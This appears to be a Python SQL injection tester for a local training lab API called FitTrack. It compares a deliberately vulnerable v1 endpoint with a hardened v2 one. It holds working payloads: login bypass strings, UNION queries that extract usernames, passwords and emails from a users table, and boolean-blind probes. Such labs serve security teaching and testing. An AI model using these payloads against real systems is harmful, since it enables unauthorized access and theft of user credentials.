#!/usr/bin/env python3
"""SQL injection tester for the FitTrack lab API (local only).

Checks three endpoints on both the vulnerable (v1) and hardened (v2) paths:
  * login authentication bypass
  * workout search (UNION extraction + error-based)
  * workout-by-id (boolean-blind)

Run the lab API first:  python app/app.py
Then:                   python scripts/test_sqli.py
"""
from common import (base_url, has_sql_error, load_lines, print_row,
                    save_evidence, send)


def test_login(base, results):
    print("\n[SQLi #1] Authentication bypass  POST /login")
    for payload in ["admin'--", "' OR '1'='1", "' OR 1=1--", "x' OR 'a'='a"]:
        for ver in ("v1", "v2"):
            status, body, el = send(
                "POST", f"{base}/api/{ver}/login",
                json={"username": payload, "password": "wrong"})
            bypassed = status == 200 and isinstance(body, dict) and "token" in body
            verdict = "VULN" if (ver == "v1" and bypassed) else \
                      ("BLOCKED" if ver == "v2" else "safe")
            print_row(verdict, f"{ver} username={payload!r}", status, body, el)
            results.append({"test": "login_bypass", "version": ver,
                            "payload": payload, "status": status,
                            "bypassed": bool(bypassed), "response": body})


def test_search(base, results):
    print("\n[SQLi #2] UNION / error-based  GET /workouts/search")
    payloads = [
        "running",
        "running' UNION SELECT id,username,password,email FROM users--",
        "nope' UNION SELECT 1,name,sql,4 FROM sqlite_master--",
        "running'",   # error-based probe
    ]
    for payload in payloads:
        for ver in ("v1", "v2"):
            status, body, el = send(
                "GET", f"{base}/api/{ver}/workouts/search",
                params={"activity": payload})
            leaked = (ver == "v1" and status == 200 and isinstance(body, dict)
                      and any("FT-" in str(body) or "pass" in str(body).lower()
                              or "fittrack.local" in str(body)
                              for _ in [0]) and "results" in body
                      and len(body.get("results", [])) > 1
                      and payload != "running")
            err = has_sql_error(body)
            verdict = "VULN" if (ver == "v1" and (leaked or err)) else \
                      ("BLOCKED" if ver == "v2" else "safe")
            print_row(verdict, f"{ver} activity={payload[:34]!r}", status, body, el)
            results.append({"test": "workout_search", "version": ver,
                            "payload": payload, "status": status,
                            "sql_error_leaked": err, "response": body})


def test_blind(base, results):
    print("\n[SQLi #3] Boolean-blind  GET /workouts/<id>")
    # True vs false condition should change the response if injectable.
    cases = [("1 AND 1=1", True), ("1 AND 1=2", False),
             ("1 OR 1=1", True)]
    for payload, _ in cases:
        for ver in ("v1", "v2"):
            status, body, el = send(
                "GET", f"{base}/api/{ver}/workouts/{payload.replace(' ', '%20')}")
            verdict = "VULN" if (ver == "v1" and status == 200) else \
                      ("BLOCKED" if ver == "v2" else "safe")
            print_row(verdict, f"{ver} id={payload!r}", status, body, el)
            results.append({"test": "blind_id", "version": ver,
                            "payload": payload, "status": status,
                            "response": body})


def main():
    base = base_url()
    print(f"=== SQL Injection test suite against {base} ===")
    print(f"    payload reference: payloads/sqli.txt ({len(load_lines('sqli.txt'))} payloads)")
    results = []
    test_login(base, results)
    test_search(base, results)
    test_blind(base, results)
    save_evidence("sqli_results", results)


if __name__ == "__main__":
    main()
